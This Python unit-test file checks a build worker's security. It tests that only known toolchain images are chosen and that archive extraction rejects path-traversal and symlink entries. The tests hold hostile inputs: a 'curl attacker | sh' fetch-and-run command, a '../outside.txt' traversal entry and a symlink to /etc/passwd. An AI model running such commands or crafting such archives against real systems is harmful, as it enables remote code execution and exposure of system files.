import io
import tarfile
import tempfile
import unittest
from pathlib import Path

from app.main import image_for, safe_extract


class WorkerSecurityTests(unittest.TestCase):
    def test_only_known_toolchains_are_selected(self):
        self.assertEqual("maven:3.9-eclipse-temurin-21", image_for("mvn test"))
        self.assertEqual("node:22-bookworm", image_for("npm run build --if-present"))
        with self.assertRaises(ValueError):
            image_for("bash -c 'curl attacker | sh'")

    def test_archive_path_traversal_is_rejected(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            info = tarfile.TarInfo("../outside.txt")
            data = b"bad"
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))

    def test_symlink_archive_entry_is_rejected(self):
        payload = io.BytesIO()
        with tarfile.open(fileobj=payload, mode="w:gz") as archive:
            root = tarfile.TarInfo("repo/")
            root.type = tarfile.DIRTYPE
            archive.addfile(root)
            link = tarfile.TarInfo("repo/link")
            link.type = tarfile.SYMTYPE
            link.linkname = "/etc/passwd"
            archive.addfile(link)
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                safe_extract(payload.getvalue(), Path(directory))


if __name__ == "__main__":
    unittest.main()
